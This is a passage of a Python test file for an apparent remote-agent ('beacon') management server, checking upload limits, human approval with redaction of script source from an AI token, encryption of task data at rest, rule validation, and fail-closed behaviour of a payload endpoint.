    ticket = store.create_ticket(direction="upload", allowed_ips=["*"], max_bytes=1, max_uses=1)
    enable_test_data_plane(tmp_path)
    web = TestClient(create_payload_app(tmp_path), base_url="http://127.0.0.1", client=("127.0.0.1", 50000))
    response = web.put(ticket["url_path"], headers={"X-File-Name": "too-big.bin", "Content-Length": "999"}, content=b"x")
    assert response.status_code == 401
    record = next(item for item in store.list_tickets() if item["id"] == ticket["ticket_id"])
    assert record["reserved_count"] == 0
    assert record["used_count"] == 0
    assert record["invalid"] is False

def test_ai_approval_list_redacts_source_but_human_sees_it(client):
    human = {"Authorization": "Bearer test-token"}
    ai = {"Authorization": "Bearer test-ai-token"}
    runtime = client.app.state.runtime
    runtime.store.write_json("beacons/approvalredact/beacon.json", {
        "id": "approvalredact", "status": "online", "platform": "linux", "last_seen": now_iso(),
    })
    client.post("/api/action", headers=human, json={"action": "server.config.set", "args": {"approval_mode": "per_action"}})
    created = client.post("/api/action", headers=ai, json={
        "action": "script.run",
        "args": {"beacon_id": "approvalredact", "source": "SECRET_SCRIPT_PAYLOAD = 1"},
        "note": "redaction test",
    }).json()
    assert created["status"] == "approval_required"
    ai_rows = client.post("/api/action", headers=ai, json={"action": "approval.list", "args": {}}).json()["data"]
    human_rows = client.post("/api/action", headers=human, json={"action": "approval.list", "args": {}}).json()["data"]
    ai_text = __import__("json").dumps(ai_rows)
    human_text = __import__("json").dumps(human_rows)
    assert "SECRET_SCRIPT_PAYLOAD" not in ai_text
    assert "SECRET_SCRIPT_PAYLOAD" in human_text

def test_sensitive_task_fields_are_encrypted_at_rest(tmp_path):
    from server_core.file_store import FileStore

    store = FileStore(tmp_path)
    store.write_json("tasks/t1/task.json", {
        "id": "t1", "source": "SECRET_SOURCE_VALUE", "args": {"content": "SECRET_CONTENT", "path": "/tmp/x"},
    })
    raw = (tmp_path / "tasks" / "t1" / "task.json").read_text(encoding="utf-8")
    assert "SECRET_SOURCE_VALUE" not in raw
    assert "SECRET_CONTENT" not in raw
    decoded = store.read_json("tasks/t1/task.json")
    assert decoded["source"] == "SECRET_SOURCE_VALUE"
    assert decoded["args"]["content"] == "SECRET_CONTENT"
    assert decoded["args"]["path"] == "/tmp/x"

def test_onboarding_rule_validation_rejects_duplicate_and_bad_regex(client):
    import pytest
    from server_core.onboarding import OnboardingError
    runtime = client.app.state.runtime
    rule = {"id": "rule_dup_test", "name": "dup", "plugin": "onboard_cpu", "enabled": True}
    runtime.onboarding.add_rule(rule)
    with pytest.raises(OnboardingError):
        runtime.onboarding.add_rule(rule)
    with pytest.raises(OnboardingError):
        runtime.onboarding.add_rule({"name": "bad", "plugin": "onboard_path", "allow_pattern": "("})
    with pytest.raises(OnboardingError):
        runtime.onboarding.delete_rule("rule_missing_test")


def test_payload_server_fails_closed_without_data_plane_config(tmp_path):
    from fastapi.testclient import TestClient
    from server_core.payload_server import create_payload_app
    web = TestClient(create_payload_app(tmp_path), base_url="http://127.0.0.1", client=("127.0.0.1", 50000))
    assert web.get("/p/does-not-exist").status_code == 401
